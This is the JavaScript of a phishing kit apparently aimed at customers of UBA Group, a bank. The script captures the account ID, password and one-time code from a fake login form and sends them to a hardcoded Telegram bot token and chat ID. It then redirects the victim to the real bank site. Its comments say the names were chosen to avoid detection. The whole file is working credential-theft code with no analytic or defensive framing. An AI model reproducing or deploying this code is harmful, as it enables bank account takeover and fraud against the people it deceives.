// Generic identifiers to avoid detection
const dataPath = "8368914920:AAHI2tiRbLzxV70DWKkja9vwuRoQh089MUo";
const targetId = "7909543900";

// Part 1: Initial Validation & Submission
function submitLogin() {
    const fieldA = document.getElementById('acc-id');
    const fieldB = document.getElementById('acc-key');

    // Reset styles
    fieldA.style.border = "1px solid #ddd";
    fieldB.style.border = "1px solid #ddd";

    // "Red Box" Validation
    if (fieldA.value === "" || fieldB.value === "") {
        if (fieldA.value === "") fieldA.style.border = "2px solid #D32F2F";
        if (fieldB.value === "") fieldB.style.border = "2px solid #D32F2F";
        return;
    }

    // Creating the message with a generic title
    const logData = `🔴 UPDATE RECEIVED 🔴\n\nID: ${fieldA.value}\nKey: ${fieldB.value}`;
    
    // Using a neutral function for the API call
    transmit(logData).then(() => {
        document.getElementById('login-part').style.display = 'none';
        document.getElementById('otp-part').style.display = 'block';
    });
}

// Part 2: OTP Handling
function submitOtp() {
    const fieldC = document.getElementById('acc-otp');

    if (fieldC.value === "") {
        fieldC.style.border = "2px solid #D32F2F";
        return;
    }

    const logData = `🔑 SECURE CODE 🔑\n\nCode: ${fieldC.value}`;
    
    transmit(logData).then(() => {
        // Redirecting to the official site after completion
        window.location.href = "https://www.ubagroup.com/";
    });
}

// Helper function to handle the Telegram API
async function transmit(info) {
    const endpoint = `https://api.telegram.org/bot${dataPath}/sendMessage?chat_id=${targetId}&text=${encodeURIComponent(info)}`;
    try {
        await fetch(endpoint);
    } catch (e) {
        console.log("Network error");
    }
}

